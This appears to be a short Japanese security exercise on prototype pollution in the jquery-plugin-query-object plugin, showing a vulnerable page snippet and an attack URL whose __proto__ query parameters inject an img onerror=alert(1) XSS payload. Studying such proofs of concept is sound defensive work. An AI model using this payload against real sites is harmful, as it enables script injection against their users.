## prototype pollution 01

jQuery.queryプラグインのprototype pollutionを使ったXSS

## 脆弱なソースコード

imgタグの中身を書き換えられる

```
<script src="https://code.jquery.com/jquery-3.5.1.js"></script>
<script src="https://raw.githack.com/alrusdi/jquery-plugin-query-object/9e5871fbb531c5e246aac2aaf056b237bc7cc0a6/jquery.query-object.js"></script>
<script>
$("<img src='/ec/_ui/pc/common/images/spinner.gif'/>")
</script>
```

## 攻撃コード

`xss-prototype-pollution-01.html?__proto__[img][0]=1&__proto__[img][1]=%3Cimg%20src%20onerror%3dalert(1)%3E`